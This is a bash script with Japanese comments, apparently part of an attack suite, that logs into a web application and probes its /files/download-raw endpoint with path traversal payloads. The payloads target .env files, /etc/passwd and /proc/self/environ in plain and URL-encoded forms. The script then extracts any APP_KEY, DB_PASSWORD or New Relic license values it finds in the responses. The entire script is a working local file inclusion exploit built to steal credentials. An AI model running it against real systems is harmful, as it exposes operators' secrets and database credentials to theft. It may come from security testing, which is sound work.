#!/bin/bash
# パストラバーサル / LFI
# ファイルダウンロード機能でサーバー上の任意ファイルを読み取る

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== パストラバーサル / LFI ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# 通常のファイルダウンロードで動作確認
log "エンドポイント確認: /files/download-raw..."
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
    "$BASE_URL/files/download-raw?path=nonexistent.txt")
ok "存在しないファイル: HTTP $STATUS"
sleep_delay

# パストラバーサル試行
PAYLOADS=(
    "../../.env"
    "../../../.env"
    "../../../../.env"
    "../../../etc/passwd"
    "../../../../etc/passwd"
    "../../../../../../etc/passwd"
    "../../../proc/self/environ"
    "..%2F..%2F.env"
    "..%2F..%2F..%2Fetc%2Fpasswd"
    "%2e%2e%2f%2e%2e%2f.env"
)

log "パストラバーサルペイロードを試行..."
for PAYLOAD in "${PAYLOADS[@]}"; do
    RESP=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        "$BASE_URL/files/download-raw?path=${PAYLOAD}")
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        "$BASE_URL/files/download-raw?path=${PAYLOAD}")

    if echo "$RESP" | grep -q "APP_KEY\|DB_PASSWORD\|NEW_RELIC"; then
        ok "!!! .env ファイル取得成功: payload='$PAYLOAD' !!!"
        echo "$RESP" | grep -E "^(APP_KEY|DB_|NEW_RELIC_LICENSE)" | head -5
    elif echo "$RESP" | grep -q "root:x:\|www-data"; then
        ok "!!! /etc/passwd 取得成功: payload='$PAYLOAD' !!!"
        echo "$RESP" | head -5
    elif [ "$HTTP_CODE" = "200" ] && [ -n "$RESP" ]; then
        warn "200 OK だが既知パターンなし: payload='$PAYLOAD' (${#RESP} bytes)"
    fi
    sleep 0.3
done

log "LFI 攻撃完了"
